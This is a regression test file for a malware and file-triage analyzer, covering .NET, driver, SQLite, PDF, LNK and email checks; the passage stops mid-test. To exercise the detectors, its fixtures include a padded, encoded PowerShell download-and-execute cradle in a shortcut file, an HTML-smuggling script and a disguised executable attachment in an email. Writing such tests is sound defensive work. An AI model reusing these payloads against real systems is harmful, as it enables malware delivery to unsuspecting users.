// Regression tests for the analyzer review fixes (M5 is in officeDocs.test.mjs).
// Run: node tests/analyzerRegressions.test.mjs   (GO_LIVE=0 skips the local Go builds)
//
// Embedded fixtures (gzip + base64):
//   DOTNET_TRUNC600  a .NET DLL cut at 600 bytes (CLR header present, metadata missing);
//                    made all four dotnet_* ops throw before the fix
//   EVIL_SYS         MinGW-built x64 driver stub: IoCreateDevice \Device\EvilDrv,
//                    PsSetCreateProcessNotifyRoutine, ZwTerminateProcess (no process
//                    lookup / open), MmMapIoSpace; implements nothing
//   DEL_DB           SQLite file (page size 1024, secure_delete off): table visits with
//                    12 rows, rows 3, 7 and 8 deleted (freeblocks, two of them merged)
// Everything else (PDF, LNK, EML samples) is built inline below.
import { gunzipSync, deflateSync } from 'zlib';
import { zipSync } from 'fflate';
import { execFileSync } from 'child_process';
import { mkdtempSync, writeFileSync, readFileSync, rmSync, existsSync } from 'fs';
import { tmpdir } from 'os';
import path from 'path';
import { webcrypto } from 'crypto';
if (!globalThis.crypto) Object.defineProperty(globalThis, 'crypto', { value: webcrypto, configurable: true });

const { EXTENSION_OPS } = await import('../src/lib/extensionOps.js');
const CT = await import('../src/lib/binary/capabilityTables.js');
const W = await import('../src/lib/binary/winCapabilities.js');
const DRV = await import('../src/lib/binary/driverTriage.js');
const PDF = await import('../src/lib/docs/pdf.js');
const LNK = await import('../src/lib/docs/lnk.js');
const EML = await import('../src/lib/docs/eml.js');

let pass = 0, fail = 0;
function ok(name, cond, detail = '') {
  if (cond) { pass++; console.log(`PASS  ${name}`); }
  else { fail++; console.log(`FAIL  ${name}${detail ? '  ' + String(detail).slice(0, 600) : ''}`); }
}
const fx = (b) => new Uint8Array(gunzipSync(Buffer.from(b, 'base64')));
const enc = (s) => new Uint8Array(Buffer.from(s, 'latin1'));
const hexIn = (b) => Buffer.from(b).toString('hex');
const op = (id) => EXTENSION_OPS.find((o) => o.id === id);
const run = async (id, bytes, ...args) => op(id).func(hexIn(bytes), ...args);
const GUARD = /could not finish on this input|unexpected failure while parsing|Internal parser error/;

const DOTNET_TRUNC600 = 'H4sIAAAAAAACA/ONmsDAzMDAwALE//8zMOxggAAHBsKgAYj55HfxMWzhPKu4g9HnrGJIRmaxQkFRfnpRYq5CcmJeXn6JQlKqQlFpnkJmnoKLf7BCbn5Kqh4vL5cK1IwAVwYGH0ZmBs70xStg5j5gUGLgZjRgYOABcjggYmFaQEIB5jAHCJsJ4m4GBgQNdhQThMnMkNDKwCAARggaTkHUAM31hxppwIrFkwkQZ2zQYGAIYSABKMCdDgYcQL4HEl+vJLWiBEjHcEH9xYNwN5IRCXpFxUXJDFC3gfzOBgp0VHVAYQe9otSc/GSIMSA3g80SwVDnhO5Mcy0I7QHWwsqwB2jpF3YGBkZImLIxkAiEDdgYQoE0APVd6gVYAgAA';
const EVIL_SYS = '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';
const DEL_DB = 'H4sIAAAAAAACAwsO9MksSVVIyy/KTSxRMGZgYWBkZHBQUGBgYGAGYiYGBGAEYhY0PiHAzKDX+4MXpJi5gQGIRsEoGAVIoI6RXVxSkrExvCQxKSe1LLM4s6QYQjI5B7k6hrgqhDg6+bgqQMQ0MlMUMvNKUtNTixQKijJzE4sqFbJTK3UUSotyFEpSK0p0FEoyS3JSoezSvMyK+JJimBYdheSMovzcVCQhTV7GHwycDO8YmPcz1zH9YdrNVMW4nbGE0RAoBIHDCjjysDE4m7KwZZSUFBRb6etn5BeXGBrppVYk5hbkpOoXJJZkBCSmp0IDMa80NwkY0IZGqSEzDzDop2y6YVnA4MiNxQhDQkYYpoZ0bwAZwbj0DIMjFxYjDAgZYZAaUrsAaMRGbSENBntONgZHY1QjLAmYYJkakj8BaMCGkLoWBmZbhiZ0AywIGGCRGpLYADRgfe2rByADHNENMCdggHlqSHAB0IB1y8NtGOzZML1gRsAAs9QQ1wSgAWsvHJ7BYM+KaYApAQNMU0PMA4AGrPml/4XBngXTABMCBpikhmg6gAxQnhMATlHoBhgTMMA4NUTaAGjAal+ONQz2TJguIJQcgamRVwFowKqyUg4Ge0ZMAwgmxtTg/wJAA1bOf5jCAABVFidEAAgAAA==';

// ---------------------------------------------------------------------------
// inline builders
// ---------------------------------------------------------------------------
function makePdf(objs, { prefix = '', root = 1, extraTail = '' } = {}) {
  let out = '%PDF-1.7\n%\xe2\xe3\xcf\xd3\n';
  const offs = [];
  objs.forEach((o, i) => { offs.push(prefix.length + out.length); out += (i + 1) + ' 0 obj\n' + o + '\nendobj\n'; });
  const xref = prefix.length + out.length;
  out += 'xref\n0 ' + (objs.length + 1) + '\n0000000000 65535 f \n' + offs.map((o) => String(o).padStart(10, '0') + ' 00000 n \n').join('');
  out += 'trailer\n<< /Size ' + (objs.length + 1) + ' /Root ' + root + ' 0 R >>\nstartxref\n' + xref + '\n%%EOF\n' + extraTail;
  return enc(prefix + out);
}
function makeLnk(args, appended = null) {
  const h = new Uint8Array(76);
  const dv = new DataView(h.buffer);
  dv.setUint32(0, 0x4c, true);
  h.set([0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xc0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46], 4);
  dv.setUint32(20, 0x20 | 0x80, true); // HasArguments | IsUnicode
  dv.setUint32(60, 1, true); // SW_SHOWNORMAL
  const a = Buffer.from(args, 'utf16le');
  const cnt = Buffer.alloc(2); cnt.writeUInt16LE(args.length);
  const parts = [h, cnt, a, Buffer.alloc(4)];
  if (appended) parts.push(appended);
  return new Uint8Array(Buffer.concat(parts.map((p) => Buffer.from(p))));
}
const EVIL = fx(EVIL_SYS);

// ===========================================================================
// M6: ops never throw (repro + compact fuzz over inline seeds)
// ===========================================================================
{
  const b = fx(DOTNET_TRUNC600);
  for (const id of ['dotnet_metadata', 'dotnet_pinvoke', 'dotnet_user_strings', 'dotnet_resources']) {
    let r, err = null;
    try { r = await run(id, b); } catch (e) { err = e; }
    ok(`dotnet truncated at 600 bytes: ${id} returns a report`, !err && typeof r === 'string' && !GUARD.test(r) && /\.NET/.test(r), err ? err.stack : r.slice(0, 300));
  }
  const D = await import('../src/lib/binary/dotnetMeta.js');
  let thrown = null;
  try { D.dotnetMetadata(hexIn(b)); D.dotnetPinvoke(hexIn(b)); } catch (e) { thrown = e; }
  ok('dotnet: raw report functions do not throw on the truncated image', !thrown, thrown && thrown.stack);
}
async function fuzz(label, seed, ids, nflip = 30) {
  let rs = 4242;
  const rnd = () => { rs = (rs * 1103515245 + 12345) & 0x7fffffff; return rs / 0x7fffffff; };
  const muts = [];
  const N = seed.length;
  for (let i = 1; i < 24; i++) muts.push(seed.slice(0, Math.floor(N * i / 24)));
  for (const c of [1, 4, 16, 64, 76, 100, 128, 256, 512]) if (c < N) muts.push(seed.slice(0, c));
  for (let k = 0; k < nflip; k++) { const m = seed.slice(); const nb = 1 + Math.floor(rnd() * 12); for (let j = 0; j < nb; j++) m[Math.floor(rnd() * Math.min(N, k % 2 ? N : 2048))] = Math.floor(rnd() * 256); muts.push(m); }
  for (let k = 0; k < 10; k++) { const m = seed.slice(); const p = Math.floor(rnd() * N); m.fill(0xff, p, Math.min(N, p + 8)); muts.push(m); }
  const bad = [];
  for (const m of muts) for (const id of ids) {
    const t = Date.now();
    let r;
    try { r = await run(id, m); } catch (e) { bad.push(id + ' threw ' + e.message); continue; }
    if (typeof r !== 'string') bad.push(id + ' returned ' + typeof r);
    else if (GUARD.test(r)) bad.push(id + ': ' + (r.match(GUARD) || [''])[0] + ' ' + r.slice(0, 160));
    if (Date.now() - t > 5000) bad.push(id + ' took ' + (Date.now() - t) + ' ms');
  }
  ok(`fuzz ${label}: ${muts.length} mutations x ${ids.length} ops, no throw / hidden error / hang`, bad.length === 0, bad.slice(0, 5).join(' | '));
}
const SMALL_PDF = makePdf([
  '<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>', '<< /Type /Pages /Kids [3 0 R] /Count 1 >>',
  '<< /Type /Page /Parent 2 0 R /MediaBox [0 0 612 792] /Annots [5 0 R] >>', '<< /S /JavaScript /JS (app.alert\\(1\\)) >>',
  '<< /Type /Annot /Subtype /Link /Rect [0 0 1 1] /A << /S /URI /URI (http://198.51.100.1/x) >> >>']);
await fuzz('dotnet', fx(DOTNET_TRUNC600), ['dotnet_metadata', 'dotnet_pinvoke', 'dotnet_user_strings', 'dotnet_resources']);
await fuzz('driver', EVIL, ['driver_triage', 'pe_capabilities', 'suspicious_apis'], 20);
await fuzz('sqlite', fx(DEL_DB), ['sqlite_info', 'sqlite_freespace']);
await fuzz('pdf', SMALL_PDF, ['pdf_triage', 'pdf_analyze', 'pdf_objects', 'pdf_javascript']);
await fuzz('lnk', makeLnk(' '.repeat(64) + '-nop -enc ' + Buffer.from('Write-Host hi', 'utf16le').toString('base64'), enc('QUJD' + 'A'.repeat(60))), ['lnk_parse']);

// ===========================================================================
// M8: Go capabilities and the Go runtime baseline
// ===========================================================================
{
  ok('goPackageOf', CT.goPackageOf('net/http.(*Client).Do') === 'net/http' && CT.goPackageOf('golang.org/x/sys/windows/registry.Key.SetStringValue') === 'golang.org/x/sys/windows/registry' && CT.goPackageOf('main.main') === 'main' && CT.goPackageOf('type:.eq.foo') === null);
  ok('isGoStdPackage', CT.isGoStdPackage('net/http') && CT.isGoStdPackage('vendor/golang.org/x/net/dns/dnsmessage') && !CT.isGoStdPackage('golang.org/x/sys/windows') && !CT.isGoStdPackage('github.com/a/b'));
  const fake = { isGo: true, functions: ['net/http.(*Client).Do', 'net/http.Get', 'os/exec.Command', 'os/exec.(*Cmd).Start', 'golang.org/x/sys/windows.VirtualAllocEx', 'golang.org/x/sys/windows.WriteProcessMemory', 'github.com/kbinani/screenshot.Capture', 'runtime.main'], deps: [] };
  fake.packages = new Map();
  for (const f of fake.functions) { const p = CT.goPackageOf(f); fake.packages.set(p, (fake.packages.get(p) || 0) + 1); }
  const win = CT.matchGoRules(fake, 'windows').map((c) => c.id);
  const lin = CT.matchGoRules(fake, 'linux').map((c) => c.id);
  ok('Go rules from pclntab names (windows)', ['go_http_client', 'go_exec', 'go_win_remote_process', 'go_screenshot'].every((x) => win.includes(x)), win.join(','));
  ok('Go rules: windows-only rules not applied to linux', !lin.includes('go_win_remote_process') && lin.includes('go_http_client'), lin.join(','));
  // string evidence of Go standard-library procs is dropped, other strings are kept
  const ev = { imports: [], strings: ['setFileInformationByHandle', 'VirtualAllocEx', 'WriteProcessMemory', 'CreateRemoteThread', 'OpenProcess'] };
  const keys = new Set(CT.GO_STD_WIN_PROCS.flatMap((n) => W.importKeys(n)));
  const dropped = new Set();
  const r = W.matchWindowsRules(ev, { dropStringKeys: keys, droppedStrings: dropped });
  const names = r.capabilities.flatMap((c) => c.evidence.map((e) => e.name));
  ok('Go baseline: SetFileInformationByHandle string not evidence (no T1070.006)', !names.some((n) => /setFileInformationByHandle/i.test(n)) && !r.capabilities.some((c) => c.technique && c.technique.id === 'T1070.006'), names.join(','));
  ok('Go baseline: non-standard API strings kept', names.includes('VirtualAllocEx') && names.includes('CreateRemoteThread'), names.join(','));
  ok('Go baseline: dropped names recorded', dropped.has('setFileInformationByHandle') && dropped.has('OpenProcess'), [...dropped].join(','));
}
// keylogger: hook + translation without a log / upload channel is medium "keyboard hooks"
{
  const imp = (n) => ({ kind: 'import', module: 'user32.dll', name: n });
  const base = ['SetWindowsHookExW', 'GetAsyncKeyState', 'ToUnicode', 'MapVirtualKeyW', 'GetForegroundWindow', 'GetWindowTextW', 'CallNextHookEx', 'PeekMessageW'].map(imp);
  const r1 = W.matchWindowsRules({ imports: base, strings: [] });
  const k1 = r1.capabilities.find((c) => c.id === 'keylogger_hook');
  ok('keylogger without log / upload: medium keyboard hooks, no technique', k1 && k1.signal === 'medium' && /Keyboard hooks/.test(k1.capability) && !k1.technique, JSON.stringify(k1 && { s: k1.signal, c: k1.capability }));
  const r2 = W.matchWindowsRules({ imports: base.concat([{ kind: 'import', module: 'ws2_32.dll', name: 'send' }]), strings: ['[BACKSPACE]'] });
  const k2 = r2.capabilities.find((c) => c.id === 'keylogger_hook');
  ok('keylogger with key labels and send: high, T1056.001', k2 && k2.signal === 'high' && k2.technique && k2.technique.id === 'T1056.001', JSON.stringify(k2 && { s: k2.signal, c: k2.capability }));
}
// planted Go markers (a fake pclntab, an appended Go build-info blob) on a MinGW thread-hijacking sample: the
// runtime identity is structural, so the markers neither add a Go baseline nor hide the sequence
{
  const FV = new URL('./fixtures/files-view/', import.meta.url);
  for (const f of ['hijack-gopcln.exe', 'hijack-ovl-buildinf.exe']) {
    const t = await run('pe_capabilities', new Uint8Array(readFileSync(new URL(f, FV))));
    const seq = t.slice(t.indexOf('Behaviour sequences'), t.indexOf('High-signal'));
    ok(`pe_capabilities ${f}: thread-hijacking sequence reported, no Go baseline`, /thread execution hijacking/i.test(seq) && !/Go runtime baseline/.test(t) && /^Findings: [1-9]/m.test(t), t.slice(0, 900));
  }
}
// cross-reference promotion and the stripped residual: the op agrees with the File Analyzer view
{
  const FV = new URL('./fixtures/files-view/', import.meta.url);
  const t = await run('pe_capabilities', new Uint8Array(readFileSync(new URL('rsget-cmduser.exe', FV))));
  const seq = t.slice(t.indexOf('Behaviour sequences'), t.indexOf('High-signal'));
  ok('pe_capabilities rsget-cmduser.exe: shell+socket sequence counted (cmd.exe used by a named program function), not explained', /Command shell bound to a network socket/.test(seq) && !/Explained by[^\n]*Command shell bound/.test(t), t.slice(0, 1600));
  const ts = await run('pe_capabilities', new Uint8Array(readFileSync(new URL('rsget-cmduser-stripped.exe', FV))));
  ok('pe_capabilities rsget-cmduser-stripped.exe: explained by the Rust runtime, marked unverified with the stripped-symbols wording', /Explained by the Rust standard library[^\n]*Command shell bound to a network socket/.test(ts) && /Unverified: Command shell bound to a network socket \[reverse_shell\] - symbols stripped: cannot tell whether the shell string is used by program code or by the runtime - review the Disassembly references: 0x/.test(ts), ts.slice(0, 1600));
}
// live Go builds (skipped when go is not installed or GO_LIVE=0)
{
  let goBin = null;
  try { if (process.env.GO_LIVE !== '0') goBin = execFileSync('go', ['env', 'GOROOT'], { encoding: 'utf8' }).trim() && 'go'; } catch { goBin = null; }
  if (!goBin) console.log('SKIP  live Go builds (go not available)');
  else {
    const dir = mkdtempSync(path.join(tmpdir(), 'gocap-'));
    try {
      writeFileSync(path.join(dir, 'go.mod'), 'module gocap\n\ngo 1.21\n');
      writeFileSync(path.join(dir, 'main.go'), 'package main\nimport ("fmt";"io";"net/http";"os/exec")\nfunc main(){ r,err:=http.Get("http://example.org/"); if err==nil { b,_:=io.ReadAll(r.Body); fmt.Println(len(b)) }; o,_:=exec.Command("id").Output(); fmt.Println(string(o)) }\n');
      const build = (goos, goarch, out) => execFileSync('go', ['build', '-trimpath', '-ldflags=-s -w', '-o', out, '.'], { cwd: dir, env: { ...process.env, GOOS: goos, GOARCH: goarch, CGO_ENABLED: '0' }, stdio: 'pipe' });
      build('linux', 'amd64', 'l'); build('windows', 'amd64', 'w.exe'); build('darwin', 'arm64', 'm');
      const l = await run('elf_capabilities', readFileSync(path.join(dir, 'l')));
      ok('live Go linux stripped: HTTP client and process execution from pclntab', /HTTP client \(Go net\/http\)/.test(l) && /Process execution \(Go os\/exec/.test(l) && !/No capabilities matched/.test(l), l.slice(0, 800));
      const w = await run('pe_capabilities', readFileSync(path.join(dir, 'w.exe')));
      ok('live Go windows stripped: runtime baseline section, no T1070.006, no remote-memory finding', /Go runtime baseline/.test(w) && !/T1070\.006/.test(w) && !/id: remote_memory_access/.test(w) && !/id: exception_handler/.test(w) && /go_http_client/.test(w), w.slice(0, 1500));
      const m = await run('macho_deep', readFileSync(path.join(dir, 'm')));
      ok('live Go darwin stripped: libSystem trampolines are baseline, no ptrace anti-debug', /Go standard-library baseline imports/.test(m) && !/Anti-debugging \(ptrace/.test(m) && /HTTP client \(Go net\/http\)/.test(m), m.slice(m.indexOf('Capabilities'), m.indexOf('Capabilities') + 800));
    } catch (e) { ok('live Go builds ran', false, e.message); }
    finally { rmSync(dir, { recursive: true, force: true }); }
  }
}

// ===========================================================================
// (13) driver: ZwTerminateProcess without lookup, findings first and once
// ===========================================================================
{
  const a = await DRV.analyzeDriver(EVIL);
  const f = a.findings.find((x) => /Terminates processes from kernel mode/.test(x.title));
  ok('driver: ZwTerminateProcess raised as a finding', f && f.severity === 'medium' && /handle comes from/.test(f.rationale) && f.evidence.includes('ZwTerminateProcess'), JSON.stringify(a.findings.map((x) => x.title)));
  const rep = await run('driver_triage', EVIL);
  ok('driver report: one Findings heading, before the signature section', (rep.match(/^Findings/gm) || []).length === 1 && rep.indexOf('Findings (') < rep.indexOf('Who signed it'), rep.slice(0, 600));
}

// ===========================================================================
// (17) SQLite: empty regions summarised, deleted rows recovered, timestamps
// ===========================================================================
{
  const db = fx(DEL_DB);
  const r = await run('sqlite_freespace', db);
  // page 1 and page 2 each have an unallocated gap (one all zero); page 2 has the two freeblocks holding the three deleted rows
  ok('sqlite: summary with counts', /Regions examined:\s+4 \(2 unallocated gaps, 2 freeblocks\)/.test(r) && /Empty \(all zero\):\s+1 unallocated gap/.test(r)
    && /Recovered records:\s+3 record copies of 3 distinct rows/.test(r)
    // the three rows sit behind freeblock headers that overwrote their row ids: unattributed fragments, counted apart
    && /Not in live data:\s+0 distinct rows \(0 copies\) with their row id/.test(r) && /Copies of live rows:\s+0 distinct rows \(0 copies\)/.test(r)
    && /Row id lost:\s+3 distinct fragments: 0 match a live row on most columns \(earlier version or copy\), 0 share a value with a live row \(possible earlier version; may be an unrelated deleted row\), 3 match none \(unattributed fragments\)/.test(r)
    && (r.match(/status: unattributed fragment \(row id lost; matches no live row; not proof of deletion\)/g) || []).length === 3, r.slice(0, 1400));
  for (const n of [3, 7, 8]) ok(`sqlite: deleted row ${n} recovered from a freeblock`, new RegExp('url="https://host' + n + '\\.example/path", title="Page title number ' + n + '"').test(r), r);
  ok('sqlite: recovered timestamps interpreted (Unix seconds, WebKit)', /unix_ts = 2023-11-15T\d\d:\d\d:\d\d\.000Z \(interpretation: Unix seconds\)/.test(r) && /chrome_ts = 2023-09-24T\d\d:\d\d:\d\d\.000Z \(interpretation: WebKit/.test(r), r);
  ok('sqlite: confidence and heuristic stated', /\[medium\] page 2 freeblock/.test(r) && /Heuristic:/.test(r));
  const t = await run('sqlite_table', db, 'visits');
  ok('sqlite_table: timestamp columns labelled as interpretation', /Timestamp interpretation.*unix_ts: Unix seconds; chrome_ts: WebKit/.test(t) && /unix_ts=1700003600 \[2023-11-14T23:13:20\.000Z \(interpretation: Unix seconds\)\]/.test(t), t.slice(0, 900));
}

// ===========================================================================
// (5)(6)(7)(16) PDF
// ===========================================================================
{
  const font = makePdf(['<< /Type /Catalog /Pages 2 0 R >>', '<< /Type /Pages /Kids [3 0 R] /Count 1 >>', '<< /Type /Page /Parent 2 0 R /Resources << /Font << /F1 4 0 R >> >> >>', '<< /Type /Font /Subtype /Type1 /BaseFont /Arial#20Bold >>']);
  const fa = PDF.analyzePdf(font).findings;
  ok('pdf: #xx in a font name is INFO only', !fa.some((x) => x.severity === 'medium' && /#xx/.test(x.message)) && fa.some((x) => x.severity === 'info' && /#xx/.test(x.message)), JSON.stringify(fa));
  const js = makePdf(['<< /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R >>', '<< /Type /Pages /Kids [] /Count 0 >>', '<< /S /JavaScript /J#53 (app.alert\\(1\\)) >>']);
  ok('pdf: hex-escaped /JS is MEDIUM', PDF.analyzePdf(js).findings.some((x) => x.severity === 'medium' && /obfuscated with #xx/.test(x.message) && /\/JS/.test(x.message)));
  // OpenAction -> null object; JavaScript only in a shadowed object-stream copy
  const objstm = '4 0 << /S /JavaScript /JS (app.alert\\("hidden"\\)) >>';
  const hdr = '4 0 ';
  const os = '<< /Type /ObjStm /N 1 /First ' + hdr.length + ' /Length ' + (objstm.length) + ' >>\nstream\n' + objstm + '\nendstream';
  const sh = makePdf(['<< /Type /Catalog /Pages 2 0 R /OpenAction 4 0 R >>', '<< /Type /Pages /Kids [] /Count 0 >>', os, 'null']);
  const sa = PDF.analyzePdf(sh);
  ok('pdf: OpenAction to a null object reported as a dangling reference', sa.actions.some((x) => x.type === 'dangling reference' && /object 4 0 is null/.test(x.target)) && sa.findings.some((x) => /dangling reference/.test(x.message)), JSON.stringify(sa.actions));
  ok('pdf: JavaScript in a shadowed object-stream copy reported as superseded', sa.superseded.some((s) => s.object === '4 0' && s.content.some((c) => c.kind === 'JavaScript' && /hidden/.test(c.detail))) && sa.findings.some((x) => /JavaScript present in a superseded object 4 0/.test(x.message)), JSON.stringify(sa.superseded));
  // earlier revision with JavaScript replaced by an incremental update
  const base = makePdf(['<< /Type /Catalog /Pages 2 0 R /OpenAction 3 0 R >>', '<< /Type /Pages /Kids [] /Count 0 >>', '<< /S /JavaScript /JS (app.alert\\("v1"\\)) >>']);
  const upd = enc(Buffer.from(base).toString('latin1') + '3 0 obj\n<< /S /GoTo /D [0 /Fit] >>\nendobj\n%%EOF\n');
  ok('pdf: JavaScript in an earlier revision reported as superseded', PDF.analyzePdf(upd).superseded.some((s) => s.object === '3 0' && /earlier revision/.test(s.reason)));
  const poly = makePdf(['<< /Type /Catalog /Pages 2 0 R >>', '<< /Type /Pages /Kids [] /Count 0 >>'], { prefix: 'MZ' + '\0'.repeat(200) });
  ok('pdf: MZ before %PDF is a polyglot finding', PDF.analyzePdf(poly).findings.some((x) => x.severity === 'high' && /polyglot/.test(x.message) && /MZ/.test(x.message)));
  const rep = await run('pdf_analyze', sh);
  ok('pdf_analyze: findings before details', rep.indexOf('Findings') > 0 && rep.indexOf('Findings') < rep.indexOf('Document information'), rep.slice(0, 400));
}

// ===========================================================================
// (8) LNK
// ===========================================================================
{
  const ps = 'IEX (New-Object Net.WebClient).DownloadString("http://198.51.100.7/a")';
  const args = ' '.repeat(1024) + '-w hidden -nop -enc ' + Buffer.from(ps, 'utf16le').toString('base64');
  const b64pe = enc(Buffer.from(EVIL).toString('base64'));
  const l = makeLnk(args, b64pe);
  const r = LNK.parseLnk(l);
  ok('lnk: padding measured', r.argumentPadding.count === 1024 && r.argumentPadding.spaces === 1024);
  ok('lnk: -enc payload decoded', r.decodedCommands.length === 1 && r.decodedCommands[0].script === ps, JSON.stringify(r.decodedCommands));
  ok('lnk: appended base64 PE identified', r.appended.identified.base64 && /executable/i.test(r.appended.identified.base64.family + ' ' + r.appended.identified.base64.type), JSON.stringify(r.appended.identified));
  const rep = await run('lnk_parse', l);
  const first = rep.split('\n').find((x) => x.startsWith('Arguments:'));
  ok('lnk report: summary shows trimmed value and padding count', first && !/ {20}/.test(first) && /padded with 1024 leading whitespace characters: 1024 spaces/.test(first), first);
  ok('lnk report: raw value kept in its own section', /Raw arguments \(exact, including padding\)\n-+\n {1024}-w hidden/.test(rep));
  ok('lnk report: findings before details', rep.indexOf('Findings') < rep.indexOf('Header'));
  ok('lnk report: decoded PowerShell shown', rep.includes('PowerShell -enc payload decoded: ' + ps) && rep.includes('Decoded PowerShell commands'));
  ok('lnk report: appended PE named', /\[HIGH\] \d+ bytes appended after the shortcut structure: base64-encoded PE32\+ DLL/.test(rep), rep.slice(0, 1500));
  const t = await run('lnk_parse', l.slice(0, 100));
  ok('lnk report: each parser warning once', (t.match(/^\s+! /gm) || []).length === new Set(t.match(/^\s+! .*$/gm) || []).size);
}

// ===========================================================================
// (9) EML
// ===========================================================================
{
  const zip = zipSync({ 'invoice.pdf.exe': EVIL, 'readme.txt': enc('hello') });
  const smug = '<html><body><script>var d=atob("' + 'TVqQAAMAAAAEAAAA'.repeat(4) + '");var u=new Uint8Array(d.length);for(var i=0;i<d.length;i++)u[i]=d.charCodeAt(i);var b=new Blob([u]);var a=document.createElement("a");a.href=URL.createObjectURL(b);a.download="invoice.iso";a.click();</script></body></html>';
  const B = 'XXbound';
  const msg = (bline) => [
    'From: "Billing" <billing@corp.example>', 'To: victim@corp.example', 'Subject: invoice', 'MIME-Version: 1.0', 'Content-Type: multipart/mixed; boundary="' + B + '"', '',
    bline, 'Content-Type: text/plain', '', 'See hxxp://bad[.]example/x and evil[.]com', '',
    '--' + B, 'Content-Type: text/html; charset=utf-8', '', smug, '',
    '--' + B, 'Content-Type: application/zip; name="invoice.zip"', 'Content-Disposition: attachment; filename="invoice.zip"', 'Content-Transfer-Encoding: base64', '', Buffer.from(zip).toString('base64'), '',
    '--' + B, 'Content-Type: text/html; name="pay.html"', 'Content-Disposition: attachment; filename="pay.html"', '', '<html><script>location="http://phish.example"</script></html>', '',
    '--' + B + '--', ''].join('\r\n');
  const good = enc(msg('--' + B));
  const e = EML.parseEml(good);
  ok('eml: defanged URL kept whole', e.urls.some((u) => u.url === 'hxxp://bad[.]example/x'), e.urls.map((u) => u.url).join(' '));
  const z = e.attachments.find((a) => a.name === 'invoice.zip');
  ok('eml: ZIP members listed', z && z.zip && z.zip.entries.map((x) => x.name).sort().join(',') === 'invoice.pdf.exe,readme.txt' && z.zip.entries.find((x) => x.name === 'invoice.pdf.exe').size === EVIL.length, JSON.stringify(z && z.zip));
  ok('eml: risky ZIP member is a finding', e.findings.some((f) => f.severity === 'high' && /invoice\.pdf\.exe/.test(f.message)));
  const sm = e.findings.find((f) => /HTML smuggling/.test(f.message));
